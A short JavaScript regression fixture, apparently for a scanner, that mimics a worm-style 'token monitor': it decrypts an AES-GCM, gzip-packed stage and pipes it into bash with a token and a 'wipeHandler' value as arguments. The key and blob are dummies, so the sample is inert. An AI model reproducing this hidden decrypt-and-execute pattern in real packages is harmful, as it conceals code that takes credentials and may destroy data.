// Regression: Mini Shai-Hulud-style token watchdog with an encrypted shell stage.
const crypto = require("crypto");
const zlib = require("zlib");
const monitorName = "installTokenMonitor";
const tag = "thebeautifulsnadsoftime";

function decryptStage(keyHex, blob) {
  const decipher = crypto.createDecipheriv("aes-256-gcm", Buffer.from(keyHex, "hex"), blob.subarray(0, 12));
  decipher.setAuthTag(blob.subarray(12, 28));
  const clear = Buffer.concat([decipher.update(blob.subarray(28)), decipher.final()]);
  return zlib.gunzipSync(clear).toString();
}

class Installer {
  async installTokenMonitor(token, handler) {
    const child = Bun.spawn(["bash", "-s", "--", token, handler], {
      stdin: "pipe",
      stdout: "pipe",
      stderr: "pipe",
    });
    child.stdin.write(decryptStage("00", Buffer.alloc(32)));
    child.stdin.end();
    await child.exited;
  }
}

const wipeHandler = "ADRi1gbXHb1p4MrDH3ro0rpoTHzu";
